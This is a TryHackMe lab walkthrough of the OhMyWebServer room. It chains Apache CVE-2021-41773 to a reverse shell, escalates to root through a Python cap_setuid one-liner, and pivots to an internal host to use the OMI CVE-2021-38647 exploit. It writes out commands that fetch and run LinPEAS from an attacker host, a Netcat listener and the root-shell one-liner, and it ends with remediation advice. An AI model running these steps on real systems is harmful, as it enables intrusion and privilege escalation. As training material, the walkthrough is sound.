# OhMyWebServer — TryHackMe Walkthrough

A walkthrough of the **OhMyWebServer** room on TryHackMe, covering network reconnaissance, web directory enumeration, and exploitation of **CVE-2021-41773** in Apache HTTP Server 2.4.49 to obtain an initial reverse shell. After gaining access as the `daemon` web-server account, local enumeration reveals a Python 3.7 capability (`cap_setuid`) that can be abused to obtain root privileges on the first host. The assessment then pivots to another system on the same internal subnet (`172.17.0.1`), transfers a static Nmap binary to enumerate its services, identifies the OMI service on port `5986`, and investigates **CVE-2021-38647** to retrieve the internal host's root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Test only systems you own or have explicit permission to assess. Target addresses, callback addresses, credentials, and flags are lab-specific. Do not reuse recovered secrets or test these techniques against third-party systems.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | OhMyWebServer |
| Difficulty | Not specified in the supplied report |
| Operating System | Linux (the report does not establish an exact distribution/version) |
| Machine Type | Boot2Root / multi-host internal pivot |
| Primary Services | SSH (22), HTTP (80) |
| Web Server | Apache HTTP Server 2.4.49 |
| Initial Vulnerability | CVE-2021-41773 — Apache path traversal / RCE |
| Initial Shell | `daemon` |
| First Host Privilege Escalation | Python 3.7 `cap_setuid` capability |
| Internal Target | `172.17.0.1` |
| Internal Service | OMI on TCP 5986 |
| Second Vulnerability | CVE-2021-38647 — OMI RCE |
| Final Objective | Retrieve the internal host's `/root/root.txt` |

## Scope

The assessment covers the externally reachable HTTP and SSH services, Apache 2.4.49 vulnerability validation, reverse-shell access, local Linux capability enumeration, and privilege escalation on the first host. It then examines network connectivity from the compromised host, discovers a second machine on the internal `172.17.0.0/24` network, transfers a static Nmap binary, enumerates the internal target, and assesses the OMI service exposed on TCP port `5986`.

## Objectives

- Enumerate exposed services and identify the Apache version.
- Discover web paths and content using Gobuster.
- Validate the Apache 2.4.49 issue CVE-2021-41773.
- Obtain a reverse shell as the `daemon` account.
- Transfer and execute LinPEAS when `wget` is unavailable.
- Identify the Python 3.7 `cap_setuid` capability.
- Abuse the capability to obtain root on the first host.
- Inspect interfaces, routes, and active connections to identify the internal network.
- Transfer a static Nmap binary to the compromised host.
- Scan the internal target `172.17.0.1`.
- Identify OMI on TCP port `5986`.
- Investigate CVE-2021-38647 and retrieve the internal root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `Apache` · `CVE-2021-41773` · `curl` · `Netcat` · `Linux Capabilities` · `getcap` · `LinPEAS` · `Python` · `Static Nmap` · `Internal Network Enumeration` · `OMI` · `CVE-2021-38647`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Gobuster web enumeration
        |
        v
Apache 2.4.49 identified
        |
        v
CVE-2021-41773 path traversal / RCE
        |
        v
Reverse shell as daemon
        |
        v
Transfer and run LinPEAS with curl
        |
        v
Find /usr/bin/python3.7 cap_setuid
        |
        v
Abuse Python capability
        |
        v
Root on first host
        |
        v
Inspect network interfaces and connections
        |
        v
Identify internal host 172.17.0.1
        |
        v
Transfer static Nmap binary
        |
        v
Scan internal host
        |
        v
Discover OMI on TCP/5986
        |
        v
CVE-2021-38647 RCE
        |
        v
Read internal /root/root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Begin with a full TCP port scan and service-version detection:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

The report identifies SSH on port `22` and HTTP on port `80`. The HTTP service is Apache `2.4.49`, which is relevant because this version is affected by CVE-2021-41773 when the vulnerable configuration is present.

![OhMyWebServer walkthrough evidence 01](assets/ohmywebserver-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the HTTP service with Gobuster:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w <WORDLIST_PATH>
```

The report uses the Web Content Discovery wordlist and records the discovered web paths.

![OhMyWebServer walkthrough evidence 02](assets/ohmywebserver-stage-02.png)

### 3. Initial Access — CVE-2021-41773

The report identifies **CVE-2021-41773**, an Apache HTTP Server 2.4.49 path traversal vulnerability that can lead to file disclosure and, under vulnerable configurations, remote code execution.

Reference: [TryHackMe — CVE-2021-41773](https://tryhackme.com/room/cve202141773).

The first screenshot for this stage records the crafted HTTP request and the resulting server response. The vulnerability should be validated only against the authorized lab target.

![OhMyWebServer walkthrough evidence 03](assets/ohmywebserver-stage-03.png)

### 4. Prepare the Reverse Shell

The report uses a Bash reverse shell to obtain interactive access. Start a Netcat listener on the attacking machine first:

```bash
nc -nvlp 1234
```

![OhMyWebServer walkthrough evidence 04](assets/ohmywebserver-stage-04.png)

The next screenshot records the crafted request that invokes the reverse-shell command through the vulnerable Apache endpoint. The callback address and port must match the listener and be reachable from the target.

![OhMyWebServer walkthrough evidence 05](assets/ohmywebserver-stage-05.png)

### 5. Confirm the Initial Shell

When the callback arrives, verify the current user and process context:

```bash
whoami
id
```

The report confirms access as the `daemon` account. The screenshot also shows shell terminal warnings, which are common with a basic reverse shell and indicate that it is not yet a fully interactive TTY.

![OhMyWebServer walkthrough evidence 06](assets/ohmywebserver-stage-06.png)

### 6. Transfer and Run LinPEAS

The report notes that `wget` is unavailable, so it uses `curl` to download LinPEAS from the attacking machine. Start a temporary HTTP server on the attacker side in the directory containing `linpeas.sh`:

```bash
python3 -m http.server 8000
```

From the target shell, retrieve and execute the script:

```bash
curl http://<ATTACKER_IP>:8000/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

![OhMyWebServer walkthrough evidence 07](assets/ohmywebserver-stage-07.png)

### 7. Identify the Python Capability

The LinPEAS output highlights a capability assigned to the Python 3.7 binary:

```text
/usr/bin/python3.7 = cap_setuid+ep
```

The `cap_setuid` capability allows the process to change its user ID. When assigned to an interpreter, this can be dangerous because it may allow arbitrary Python code to change the process UID to `0`.

The report uses `getcap` to confirm the capability:

```bash
getcap -r / 2>/dev/null
```

![OhMyWebServer walkthrough evidence 08](assets/ohmywebserver-stage-08.png)

### 8. Privilege Escalation on the First Host

The report abuses the Python capability to set the process UID to root and spawn a shell. The demonstrated command is:

```bash
/usr/bin/python3.7 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

Verify the resulting identity:

```bash
whoami
id
```

The screenshot shows the shell running as `root`, confirming privilege escalation on the first host.

![OhMyWebServer walkthrough evidence 09](assets/ohmywebserver-stage-09.png)

### 9. Inspect the Internal Network

After obtaining root on the first host, inspect its network interfaces and active connections to identify other systems on the same internal subnet:

```bash
ifconfig
netstat -ano
```

The report identifies the internal address `172.17.0.1` as another host on the subnet. This is a separate target from the initial externally exposed machine.

![OhMyWebServer walkthrough evidence 10](assets/ohmywebserver-stage-10.png)

### 10. Transfer a Static Nmap Binary

The compromised host does not have a suitable Nmap binary available. The report downloads a static Linux x86_64 Nmap binary from the referenced GitHub repository using `curl`.

Reference: [Static Nmap binary repository](https://github.com/andrew-d/static-binaries/blob/master/binaries/linux/x86_64/nmap).

On the attacking machine, make the binary available through a temporary HTTP server. From the compromised host:

```bash
curl http://<ATTACKER_IP>:8000/nmap -o nmap
chmod +x nmap
```

![OhMyWebServer walkthrough evidence 11](assets/ohmywebserver-stage-11.png)

### 11. Enumerate the Internal Host

Use the transferred Nmap binary to scan the internal target:

```bash
./nmap -sT -p- 172.17.0.1
```

The report identifies the following relevant ports:

| Port | Service / Observation |
|---|---|
| 22/tcp | SSH |
| 80/tcp | HTTP |
| 5985/tcp | Closed in the recorded scan |
| 5986/tcp | Open — OMI / HTTPS management service |

The screenshot captures the internal scan results.

![OhMyWebServer walkthrough evidence 12](assets/ohmywebserver-stage-12.png)

### 12. Identify OMI and CVE-2021-38647

The report identifies the service on TCP port `5986` as **Open Management Infrastructure (OMI)**. It then references CVE-2021-38647, a remote code execution vulnerability affecting vulnerable OMI installations.

References:
- [HackTricks — OMI pentesting](https://book.hacktricks.xyz/network-services-pentesting/5985-5986-pentesting-omi)
- [Horizon3.ai — CVE-2021-38647](https://github.com/horizon3ai/CVE-2021-38647)

![OhMyWebServer walkthrough evidence 13](assets/ohmywebserver-stage-13.png)

### 13. Exploit OMI and Retrieve the Internal Root Flag

The report uses the referenced CVE-2021-38647 proof of concept against `172.17.0.1`. It downloads the script to the compromised host, makes it executable, and runs it with the internal target address and a command to read the root flag.

The report's demonstrated command structure is:

```bash
python3 CVE-2021-38647.py <INTERNAL_TARGET_IP> -c '<COMMAND>'
```

Use the exact arguments supported by the checked-out proof of concept. In the lab report, the command executes a root-context read of `/root/root.txt` on the internal target. The final screenshot shows the proof-of-concept output and the root flag response.

**Important:** The OMI exploit is a separate attack against the second internal host. Do not confuse this final flag with the root access obtained earlier on the first host through the Python capability.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Apache 2.4.49 vulnerable to CVE-2021-41773 | Critical | Path traversal and potential remote code execution on the web server |
| Python 3.7 assigned `cap_setuid` capability | Critical | Allows a process using the interpreter to change its UID to root |
| Internal network reachable from compromised host | High | Enables lateral discovery and access to services not exposed externally |
| OMI exposed on TCP port 5986 | Medium | Exposes a management service to the internal network |
| Vulnerable OMI version affected by CVE-2021-38647 | Critical | Allows remote code execution on the internal host |

## Remediation Recommendations

- Upgrade Apache HTTP Server to a fixed version and ensure vulnerable path traversal configurations are removed.
- Disable unnecessary CGI/script execution and apply strict filesystem access controls.
- Remove `cap_setuid` from general-purpose interpreters such as Python. Capabilities should be granted only to narrowly scoped binaries that require them.
- Audit file capabilities regularly with `getcap -r /`.
- Restrict outbound and lateral network connectivity from web-server workloads.
- Segment internal management services and allow access only from trusted administrative systems.
- Patch or remove vulnerable OMI installations and restrict TCP port `5986` to authorized management sources.
- Monitor suspicious HTTP traversal requests, unexpected child processes from Apache, capability abuse, and OMI management activity.
- Use least privilege for service accounts and avoid granting web-server processes access to privileged interpreters.
- Rotate credentials and review systems for persistence after exploitation.

## References

- [TryHackMe — CVE-2021-41773](https://tryhackme.com/room/cve202141773)
- [CVE-2021-41773 — Apache HTTP Server Path Traversal](https://nvd.nist.gov/vuln/detail/CVE-2021-41773)
- [HackTricks — OMI pentesting](https://book.hacktricks.xyz/network-services-pentesting/5985-5986-pentesting-omi)
- [Horizon3.ai — CVE-2021-38647](https://github.com/horizon3ai/CVE-2021-38647)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [LinPEAS](https://github.com/peass-ng/PEASS-ng)

---

*All 13 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX sequence: Nmap, Gobuster, CVE-2021-41773 request, listener, reverse-shell request, initial shell, LinPEAS transfer, capability discovery, Python capability escalation, internal network inspection, static Nmap transfer, internal port scan, and OMI exploit output. Commands are copyable; target and callback addresses use placeholders.*
